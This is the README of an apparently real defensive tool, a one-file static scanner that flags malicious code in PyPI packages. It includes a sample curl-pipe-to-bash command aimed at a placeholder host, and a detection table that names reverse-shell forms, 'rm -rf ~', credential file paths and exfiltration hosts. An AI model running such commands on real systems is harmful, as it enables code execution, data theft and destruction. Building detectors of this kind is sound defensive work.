# pypi-audit

**Scan PyPI packages for malicious code before `pip install` runs it.** One file, zero
dependencies, Python 3.9+, MIT.

```bash
python3 pypi_audit.py requests                  # latest sdist + wheel from PyPI
python3 pypi_audit.py some-pkg==0.3.1
python3 pypi_audit.py --requirements requirements.txt
python3 pypi_audit.py ./some-pkg-0.3.1.tar.gz   # or a .whl, an extracted sdist / wheel dir, setup.py, a .pth
python3 pypi_audit.py --text 'import os; os.system("curl -s https://x.invalid/i.sh | bash")'
# 🔴 <text>  [CRITICAL]  score=25  (1 findings, 2 info)
#     CRITICAL Download & Execute  <text>:1  (runs at import)
```

Nothing is installed and none of the package's code runs. The sdist and wheel are downloaded
into memory and read as text. Wheels over 4 MB are read with HTTP range requests, one member at
a time, so a 500 MB GPU wheel costs only its `.py` files.

## Use it from your coding agent

```
/plugin install pypi-audit --marketplace eltociear/supply-chain-audit     # Claude Code
npx skills add eltociear/pypi-audit                                       # Codex, Cursor and others
```

Then ask, for example, *"Are these PyPI packages safe to install?"* The agent runs the scanner, reads the flagged code and explains
what it found. For all 24 ecosystems at once, install
[supply-chain-audit](https://github.com/eltociear/supply-chain-audit) instead.

## Why this exists

`pip install` can run third-party code on your machine in four places before you call the
library yourself:

| When | What runs | How often |
| --- | --- | --- |
| **Build / install** | the sdist's `setup.py`, an in-tree PEP 517 backend (`backend-path`), hatch / pdm / poetry build hooks, and the local modules `setup.py` imports | once, as you, with your CI secrets in the environment |
| **Interpreter startup** | any line of a `.pth` file in site-packages that starts with `import` | **every** time Python starts, in every process, for as long as the package is installed |
| **Import** | the module top level of the package | the first `import` |
| **Runtime** | everything else, console scripts | when you call it |

`pip-audit`, `safety` and Dependabot answer a different question: does this version have a
**known** advisory? None of them reads the code. The real PyPI incidents looked like this:

- **ctx (2022):** a hijacked package whose constructor joined every environment variable,
  base64-encoded them and sent them to a Heroku app.
- **W4SP / "wasp" stealer typosquats (2022-23):** `setup.py` with an `exec(base64…)` /
  `exec(Fernet(…).decrypt(…))` loader pushed hundreds of columns to the right, off-screen. Stage
  two stole Discord tokens, browser passwords and cookies.
- **torchtriton (2022):** dependency confusion against PyTorch nightly. At import it collected
  the hostname, user, cwd, `~/.ssh` and `~/.gitconfig` and exfiltrated them as DNS queries.
- **ultralytics (2024):** a compromised release that downloaded and ran an XMRig miner.
- **`.pth` persistence (2024):** packages that drop or ship a `.pth` file whose `import` line
  decodes and runs a payload at every interpreter start.
- **Crypto clippers:** typosquats that watch the clipboard and swap wallet addresses.

Each of these has an inert canary in `tests/fixtures/`, and each fires at the right severity.

## The context model

Severity depends on **when** the matched code runs. pypi-audit works that out per file and per line:

- **install:** `setup.py`, the build backend named by `build-backend` + `backend-path`, hatch
  (`[tool.hatch.build.hooks.custom]` → `hatch_build.py`), pdm (`pdm_build.py`), poetry
  (`[tool.poetry.build] script`), plus every local module `setup.py` imports or `exec(open(…))`s.
- **startup:** each `import` line in a `.pth` file, and the module top level of whatever it imports.
- **import:** module-level statements of package code. The tokenizer separates top-level
  statements from `def` / `class` bodies and from the `if __name__ == "__main__":` block. A
  function that module-level code calls (`def _ping(): …` then `_ping()`) runs at import too,
  followed up to three calls deep. So does a function `setup.py` imports from a local module and
  calls.
- **runtime:** everything else.

**A HIGH finding at install, startup or import time becomes CRITICAL.** The same webhook call
inside a function body stays HIGH, because nothing runs it until you do.

Text that never executes is **demoted to INFO**: comments and docstrings are masked with the
tokenizer before matching (offsets kept). `curl … | sh` inside a string that never reaches
`os.system` / `subprocess` / `exec` is an install hint in an error message. Files under
`tests/`, `docs/`, `examples/` and `benchmarks/` are INFO unless something at install or startup
time runs them.

## What it flags

| Pattern | Severity |
| --- | --- |
| Download & execute (`curl … \| sh` handed to a shell, `exec(urlopen(…).read())`, `iex (iwr …)`) | CRITICAL |
| Environment dump (`json.dumps(dict(os.environ))`, `str(os.environ)`, `data=os.environ`) **+ a network sink** in the file | CRITICAL |
| Environment walk + base64 + send to a collector / hobby-host (the ctx shape) | CRITICAL |
| Credential store (`~/.pypirc`, `~/.ssh/id_*`, `~/.aws/credentials`, `.netrc`, `.git-credentials`, kube/docker config) **+ an exfil host / raw IP / DNS beacon** | CRITICAL |
| `.pth` line that decodes, execs a non-literal, spawns, or touches the network | CRITICAL |
| Reverse shell (`os.dup2(sock.fileno(), 0)`, `/dev/tcp/…`, `bash -i >&`) | CRITICAL |
| Destructive (`shutil.rmtree(Path.home())`, `rm -rf ~`) | CRITICAL |
| Worm (PyPI upload with a harvested token, TruffleHog) | CRITICAL |
| `exec` / `eval` of base64 / zlib / marshal / hex / `chr()`-joined / Fernet-decrypted data, `eval` fetched by an escaped name, a decoded shell command | HIGH |
| Python source hidden in base64 / hex / zlib / lzma / bz2 layers (statically peeled and scanned as its own layer) next to an exec / process sink | HIGH |
| Malware obfuscator kits (Hyperion, BlankOBF, Vare, Kramer banners) | HIGH |
| Dependency-confusion beacon: host name + user name + a network call in install / import-time code | HIGH |
| `install` / `develop` command override that makes a network call, runs a `.exe`, or shells out to curl / wget / nc | HIGH |
| Download and launch: `.pyz` run with `python3`, `os.startfile`, `start`, hidden PowerShell `DownloadFile`, `curl -o f && start f`, `exec()` of a fetched body, `node -e` / `python -c` on a fetched body | HIGH / CRITICAL |
| PE / ELF bytes written out from a bytes literal | HIGH |
| Credential store read + network call, both at import / install time; hard-coded Telegram bot token + network | HIGH |
| Whitespace-hidden code (200+ columns of padding, then `exec` / `__import__`) | HIGH |
| Browser / Discord / wallet theft (`Login Data`, Discord `leveldb`, `dQw4w9WgXcQ:`, wallet extension IDs, Keychain) | HIGH |
| Exfiltration hosts (literal Discord / Telegram / Slack webhooks, webhook.site, pipedream, paste sites, ngrok / cloudflared tunnels, OAST / interactsh / Burp collaborator) **+ network** | HIGH |
| DNS exfiltration (host / user / file data built into a lookup name) | HIGH |
| Writing a `.pth` into site-packages | HIGH |
| Dropper (download → `chmod +x` → run, no checksum in the file; CRITICAL if a miner) | HIGH |
| Cryptominer (`stratum+tcp://`, `xmrig`, `--donate-level`, known pools) | HIGH |
| Crypto clipper (clipboard write + wallet-address regex in the same file) | HIGH |
| Unverified network I/O in `setup.py` / a build backend | MEDIUM |
| `.pth` line that copies / replaces / deletes files at every start (package-override shims) | MEDIUM |
| `curl \| sh` in a shell script shipped as package data (runs only if a person runs it) | MEDIUM |
| Raw public-IP URL, TLS verification off, rc-file / cron / Run-key persistence (install / startup time only) | MEDIUM |

Capabilities that popular packages use every day are reported as INFO (`--verbose`) and never
scored: `.pth` startup lines (namespace packages, `distutils-precedence.pth`, coverage hooks),
subprocess, network, reading credential files, `exec(open('pkg/version.py').read())`,
environment walks, clipboard access, PyArmor runtimes, embedded blobs.

## Calibrated, not noisy

A scanner that flags every `subprocess`, every `verify=False` and every `~/.netrc` read gets
switched off within a day. Measured on the most-downloaded PyPI packages (latest sdist +
wheel of each):

| | Calibration (1,375) | **Held-out** (800, never tuned against) |
| --- | --- | --- |
| Naive, context-free signature pass | 111 (8.1%) | 53 (6.6%) |
| Naive + capability rules (credential paths, dynamic exec, setup.py exec/network, any `.pth` import) | 320 (23.3%) | 128 (16.0%) |
| pypi-audit, HIGH+ | 3 → **0** after calibration | **2 (0.25%)** with frozen rules |

Calibration = top 1,200 by downloads plus every sdist-only or `.pth`-shipping package in ranks
2,001-5,000 (176). Held-out = ranks 1,201-2,000, scanned once after the rules were frozen. Both
held-out hits were shell scripts shipped as package data (a dataset fetcher and a CI template)
that pipe a well-known installer into a shell. They are MEDIUM since a post-freeze fix, and the
2 / 800 figure is the one we stand by.

**Full results: [FINDINGS.md](FINDINGS.md).**

## Recall on real malware

Measured on 1,000 PyPI packages from the
[DataDog malicious-software-packages dataset](https://github.com/DataDog/malicious-software-packages-dataset)
(human-triaged, 2022-2026, stratified by year), read statically in memory. Clone waves were
deduplicated, and the tune and held-out splits share no package and no kit family. Rules were
frozen before the held-out scan:

| Distinct payloads detected at HIGH+ | Tune (311) | **Held-out (210)** |
| --- | --- | --- |
| v0.1.0 rules | 46.6% | 54.1% |
| v0.2.0 (frozen) | 86.5% | **75.7%** |

The dataset was mostly found *by* GuardDog, so it is biased toward GuardDog-style shapes. What
pypi-audit still misses: install-time actions no rule models (git-cloning a stealer into the
Startup folder), payloads in runtime functions of typosquatted library clones, cross-file
download-then-run (the compromised ultralytics release), and stubs whose payload is a malicious
dependency. The new rules added **no HIGH+ false positives** on 2,142 re-fetched benign packages
(the top 1,200, the 176 install-time extras, and a fresh ranks 2,001-2,800 held-out, where
1 / 767 is a pre-existing hit on red-team attack templates). **Method, miss classes and the
precision re-check: [RECALL.md](RECALL.md).**

## How it differs from GuardDog

[DataDog/guarddog](https://github.com/DataDog/guarddog) is the established open-source tool in
this space, and it is broader: semgrep + YARA rules, metadata heuristics (typosquatting, new
maintainer emails, empty descriptions), npm / Go / GitHub Actions support. Use it if those fit.
pypi-audit makes different trade-offs:

- **One file, zero dependencies.** `curl` it into a CI job and run it with the system Python 3.9+.
  No semgrep, no YARA, no pip install, and so no supply chain of its own.
- **Execution-context escalation.** The same pattern is scored by *when* it runs: install,
  interpreter startup, import, or runtime. Comments and docstrings are masked and test or docs
  trees are demoted. Most of the false-positive work happens here.
- **`.pth` awareness.** `.pth` files are parsed the way `site.py` does, each `import` line is
  scanned as startup code, and the modules it imports are scanned with startup context.
  Writing a `.pth` into site-packages is its own rule.
- **A measured, held-out false-positive rate** on the most-downloaded packages, reported with
  rules frozen before the held-out scan (see FINDINGS.md).
- **A measured, held-out recall** on real malware (DataDog dataset, family-disjoint split,
  rules frozen before the held-out scan, see RECALL.md).
- **No metadata heuristics.** pypi-audit doesn't score typosquat names, maintainer changes or
  release age. Pair it with something that does.

## Usage

```bash
python3 pypi_audit.py <pkg>[==version] [...]      # PyPI (PYPI_AUDIT_INDEX to override the JSON API)
python3 pypi_audit.py --requirements requirements.txt   # pinned or not, follows -r includes
python3 pypi_audit.py <dir|setup.py|file.py|x.pth|x.whl|x.tar.gz|x.zip>
python3 pypi_audit.py --build-only ...            # only install / startup code (setup.py, backends, .pth)
python3 pypi_audit.py --json ...                  # machine-readable
python3 pypi_audit.py --verbose ...               # include INFO context
python3 pypi_audit.py --naive ...                 # also print what a context-free pass would flag
```

Exit code **2** if any target is HIGH or CRITICAL:

```yaml
- run: curl -sSLO https://raw.githubusercontent.com/eltociear/pypi-audit/main/pypi_audit.py
- run: python3 pypi_audit.py --requirements requirements.txt
```

As a library:

```python
import pypi_audit
r = pypi_audit.audit_pypi("requests")
r["risk_level"], r["findings"], r["pth_files"], r["build_files"]
```

Tests: `python3 -m unittest` (14 tests: 17 inert malicious canaries modelled on the incidents above, 17 benign controls modelled on real packages, 2 MEDIUM-only shapes, plus unit checks). Corpus run: `scripts/bulk_scan.py`.

## Limits

This is static, pattern-based analysis. A determined attacker can split a payload across files,
fetch stage two at runtime from an innocuous host, or use a fresh collector. A SAFE result means
"no known-bad shape", not proof. Treat findings as leads for human review, not verdicts.
Compiled extensions (`.so` / `.pyd`) and native build files (`CMakeLists.txt`, `meson.build`)
are not analysed. Files over 1.5 MB are skipped as generated, except `setup.py`, which is read
clipped to its first and last 750 KB. Base64 / hex layers are decoded, but custom ciphers (XOR
keystreams, `compile()` of a computed string) are not. Data flow is tracked within a file only. When a wheel exists, an sdist
over 8 MB is skipped, because pip installs the wheel. There are no typosquat or metadata checks.

## Related

Same family, same method (precision-calibrated, held-out numbers):
[mcp-audit](https://github.com/eltociear/mcp-audit) (MCP servers and agent skills),
[npm-audit](https://github.com/eltociear/npm-audit) (npm install scripts),
[crate-audit](https://github.com/eltociear/crate-audit) (Rust build scripts and proc-macros).

*Findings are pattern matches that warrant human review, not verdicts. Report suspected
malicious packages to PyPI (security@pypi.org or the "Report project as malware" link on the
project page), not as unverified public accusations.*

MIT licensed.
